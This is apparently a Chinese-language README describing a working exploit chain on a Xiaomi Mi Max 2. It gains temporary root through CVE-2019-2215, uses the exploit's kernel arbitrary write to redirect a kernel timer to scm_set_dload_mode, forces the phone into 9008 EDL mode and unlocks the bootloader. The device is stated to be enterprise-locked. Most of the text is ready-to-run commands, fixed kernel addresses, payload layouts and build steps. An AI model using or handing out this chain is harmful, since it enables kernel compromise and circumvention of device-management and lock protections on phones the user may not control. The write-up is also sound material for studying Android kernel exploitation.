# Xiaomi Mi Max 2 (oxygen) — 锁定 BL 下的临时 root → 9008 (EDL)

记录 2026-12-29 在这台 Mi Max 2 上实际跑通的一条路：**不改 BL、不拆机，从 Android 进 9008**。

设备：Xiaomi Mi Max 2（`oxygen`，MSM8953 / Snapdragon 625，eMMC），Android 7.1.1，内核
`3.18.31-perf-g9e0bf5d`，KASLR 关闭（地址固定）。当时 BL 锁定（`fastboot oem device-info`
→ `Device unlocked: false`），官方解锁通道被拒（"企业定制设备，当前账号没有权限解锁"）。

---

## 1. 临时 root — CVE-2019-2215

工具来自 [lyzyyds66/mi-max2-cve-2019-2215](https://github.com/lyzyyds66/mi-max2-cve-2019-2215)
的 `exploit2` + `rootshell`（CVE-2019-2215，binder_thread UAF，Project Zero / Jann Horn）。

```sh
adb push exploit2 rootshell /data/local/tmp/
adb shell "chmod 755 /data/local/tmp/exploit2 /data/local/tmp/rootshell"

# 每次重启后都要重新跑
adb shell "/data/local/tmp/exploit2"
#   [*] readv returned 4180 (expected 4180) errno=0 w_done=1 d_done=1
#   [*] exploit2 finished

adb shell "/data/local/tmp/rootshell id"
#   uid=0(root) gid=0(root) groups=0(root) context=u:r:kernel:s0
adb shell "/data/local/tmp/rootshell getenforce"
#   Permissive
```

exploit2 把 `modprobe_path` 改成 `/data/local/tmp/wb.sh` 并触发，启动 rootshell、把 SELinux
置 permissive。**重启即失效**，每次重启后重跑 `exploit2` 即可。

小坑：root 下要 `echo 0 > /proc/sys/kernel/kptr_restrict`，`/proc/kallsyms` 才会显示真地址。
另外 `adb shell "/data/local/tmp/rootshell sh -c '...'"` 这种多层引号很容易出错，
要写脚本就 `adb push` 一个 `.sh` 文件然后 `rootshell sh /data/local/tmp/x.sh`。

---

## 2. 为什么普通路进不了 9008

- `fastboot oem edl` → `FAILED (remote: 'Need to unlock the device to use this command')`
- `adb reboot edl` → 普通重启（oxygen 的 aboot 没有 edl 分支）
- `echo 1 > /sys/module/msm_poweroff/parameters/download_mode` 然后 `echo c > /proc/sysrq-trigger`
  → 进的是 **900E**（不是 9008）。

内核 `drivers/power/reset/msm-poweroff.c`（oxygen-n-oss）：

```c
#define SCM_DLOAD_MODE   0x10
#define SCM_EDLOAD_MODE  0x01
#define SCM_DLOAD_CMD    0x10

int scm_set_dload_mode(int arg1, int arg2)
{
    struct scm_desc desc = { .args[0] = arg1, .args[1] = arg2,
                             .arginfo = SCM_ARGS(2) };
    if (!scm_dload_supported) {
        if (tcsr_boot_misc_detect)
            return scm_io_write(tcsr_boot_misc_detect, arg1);
        return 0;
    }
    ...
    return scm_call2_atomic(SCM_SIP_FNID(SCM_SVC_BOOT, SCM_DLOAD_CMD), &desc);
}

static void set_dload_mode(int on)   /* 内核里唯一入口，on 只会传 0x10 */
{
    ...
    ret = scm_set_dload_mode(on ? SCM_DLOAD_MODE : 0, 0);
    dload_mode_enabled = on;
}
```

- `0x10`（`SCM_DLOAD_MODE`）→ **900E**：PBL 的 Sahara 只接受命令模式，不给传 firehose
  （HELLO 回 mode=0/2 都吃 END_TRANSFER status=9/0x1B）。
- 低位 nibble `0x01`（`SCM_EDLOAD_MODE`）→ **9008**。内核里这个宏定义了但**没有任何调用者**
  （`reboot edl` 分支被删了）。
- 直接写 TCSR（0x0193D100）在 EL1 会 data abort（XPU 保护，非安全世界写不了）。
  但 TZ 的通用 **SCM_IO_WRITE**（`SCM_SVC_IO=0x05, SCM_IO_WRITE=0x02`）可以写：
  `scm_io_write(0x0193d100, 1)` 之后 readback 低 nibble=1。

所以目标：**在 EL1 调用 `scm_set_dload_mode(1, ...)`**。

---

## 3. 手段：劫持 `key_gc_timer` 调 `scm_set_dload_mode(1)`

用 exploit2 自带的 24 字节任意写（`PATH_LEN` 那一笔）改内核数据。

### 关键地址（kallsyms）

| 符号 | 地址 |
|---|---|
| `scm_set_dload_mode` | `0xffffffc00087b234` |
| `key_gc_timer` | `0xffffffc0014fa310` |
| `key_gc_timer` +32 (function) | `0xffffffc0014fa330` |
| `key_gc_delay` | `0xffffffc0014fa360` |
| `scm_dload_supported` | `0xffffffc001a45691` |
| `tcsr_boot_misc_detect` | `0xffffffc001a45698` |
| `dload_mode_addr` | `0xffffffc001a456a0` |
| `dload_mode_enabled` | `0xffffffc001a456a8` |
| `download_mode` | `0xffffffc001a456ac` |

3.18 的 `struct timer_list`（这台机器 `CONFIG_TIMER_STATS=y`，80 字节）：

```
+0  entry (16)      +16 expires (8)     +24 base (8)
+32 function (8)    +40 data (8)
+48 slack (4)       +52 start_pid (4)   +56 start_site (8)   +64 start_comm[16]
```

`key_gc_timer` 由 `key_schedule_gc()` 用 `mod_timer` 武装（`security/keys/gc.c`），
用户态可用 `keyctl(KEYCTL_SET_TIMEOUT)` → `key_set_timeout()` → `key_schedule_gc(expiry + key_gc_delay)`
直接触发。回调 `fn(data)` → x0 = data = 1 → `scm_set_dload_mode(1, x1)`。

### 流程

```
exploit_e1   # 24B → 0xffffffc0014fa330: {fn=0xffffffc00087b234, data=1, slack=0, start_pid=0}
             #   + 4B zero → 0xffffffc001a45690  (清 scm_pmic_arbiter_disable_supported / scm_dload_supported)
             #   → 之后 scm_set_dload_mode 走 fallback: scm_io_write(tcsr_boot_misc_detect, arg1)

exploit_e2   # 24B zero → 0xffffffc001a456a0  (dload_mode_addr / dload_mode_enabled / download_mode / emergency…)
             #   + 4B zero → 0xffffffc0014fa360  (key_gc_delay = 0 → 不用等 300s)

keytool      # add_key("user",…) + keyctl(15=KEYCTL_SET_TIMEOUT, serial, 3)
             #   → mod_timer(key_gc_timer, now+3s)
             #   3 秒后回调 → scm_set_dload_mode(1, x1) → scm_io_write(0x193d100, 1) → TCSR=1
             #   验证：dmesg 里没有新的 "scm_call failed: func id 0x82000502 …"（失败会打印）

exploit_e3   # 24B zero → 0xffffffc001a45698: tcsr_boot_misc_detect=0, dload_mode_addr=0,
             #   dload_mode_enabled=0, download_mode=0
             #   → 关键：否则重启时 msm_restart_prepare() 先 set_dload_mode(0) 会把 TCSR 清回 0
             #   (scm_dload_supported=0 且 tcsr=0 时 scm_set_dload_mode 直接 return 0，不再碰 TCSR)
             #   + 4B zero → 0xffffffc001a45690

reboottool   # reboot(LINUX_REBOOT_MAGIC1=0xfee1dead, MAGIC2=0x28121969,
             #        LINUX_REBOOT_CMD_RESTART2=0xa1b2c3d4, "edl")
             #   → msm_restart_prepare("edl") → need_warm_reset=true → PON_POWER_OFF_WARM_RESET
             #   → warm reset 保留 TCSR → PBL 读低 nibble=1 → 9008
```

实际命令（用 `rootshell` 或 adb shell 都行，exploit 本身是 exploit2 的同一套时序）：

```sh
adb push tools/bin/exploit_e1 tools/bin/exploit_e2 tools/bin/exploit_e3 \
         tools/bin/keytool tools/bin/reboottool /data/local/tmp/
adb shell "chmod 755 /data/local/tmp/exploit_e* /data/local/tmp/keytool /data/local/tmp/reboottool"

adb shell "/data/local/tmp/exploit_e1"   # readv returned 4180 (expected 4180) … exploit2 finished
adb shell "/data/local/tmp/exploit_e2"
adb shell "/data/local/tmp/keytool"      # add_key=…  set_timeout=0
sleep 5
adb shell "/data/local/tmp/exploit_e3"
adb shell "/data/local/tmp/rootshell /data/local/tmp/reboottool"
```

随后设备消失，Windows 出现 `Qualcomm HS-USB QDLoader 9008 (COMx)`
（`USB\VID_05C6&PID_9008`）。实测重新出现时间 ~5 秒内。

> 注意：`exploit_e1/e2/e3` 必须按这个顺序，e3 一定要在 timer 触发之后才做
> （先把 tcsr_boot_misc_detect 清零会导致 scm_io_write fallback 也不执行）。

---

## 4. 解锁（附）

进了 9008 之后：
- 直接用 firehose/emmcdl 改 `devinfo`（`0x10=1, 0x18=1`）**无效**——ACK 写入成功，但重启后
  devinfo 被 bootloader 恢复原样（`verifiedbootstate` 仍是 green）。
- 最后用 **UnlockTool** → Xiaomi Mi Max 2 (oxygen) → `[EDL] UNLOCK BOOTLOADER`，
  写 `unlocktool1` / `unlocktool2` 两个分区 → 重启后生效：
  `ro.boot.verifiedbootstate=orange`、`ro.boot.flash.locked=0`、`ro.secureboot.lockstate=unlocked`。

## 5. 文件

```
tools/exploit_e1.c   exploit_e2.c   exploit_e3.c    # exploit2.c 改地址/改 payload 的三份
tools/keytool.c                                    # add_key + keyctl SET_TIMEOUT (freestanding)
tools/reboottool.c                                  # reboot(RESTART2,"edl") (freestanding)
tools/bin/…                                         # 已编译的 aarch64-linux-musl 静态二进制
```

编译（zig 0.13）：

```sh
zig cc -target aarch64-linux-musl -O2 -static -o exploit_e1 exploit_e1.c
zig cc -target aarch64-linux-musl -O2 -static -o keytool keytool.c
zig cc -target aarch64-linux-musl -O2 -static -nostdlib -Wl,-e,main -o reboottool reboottool.c
```

exploit_e* 源自 [lyzyyds66/mi-max2-cve-2019-2215](https://github.com/lyzyyds66/mi-max2-cve-2019-2215)
的 `exploit/exploit2.c`（CVE-2019-2215，原作者 Jann Horn / Project Zero），只改了
`MODPROBE_PATH`→写目标、`SELINUX_ENFORCING`→4B 零写目标、`PAYLOAD_PATH`→24 字节 payload。

## 6. 参考

- CVE-2019-2215 — Project Zero (Jann Horn)
- lyzyyds66/mi-max2-cve-2019-2215 — 本机 exploit2/rootshell
- MiCode/Xiaomi_Kernel_OpenSource `oxygen-n-oss` — `drivers/power/reset/msm-poweroff.c`、
  `security/keys/gc.c`、`kernel/params.c`、`arch/arm/boot/dts/qcom/msm8953.dtsi`
  （`tcsr-boot-misc-detect` reg = `0x193d100`）
- ASUS ZE520KL EDL writeup (proshiv85-byte/edl-autoboot-ze520kl) — SCM_IO_WRITE 写 TCSR 0x0193D100 低位=1 → 9008
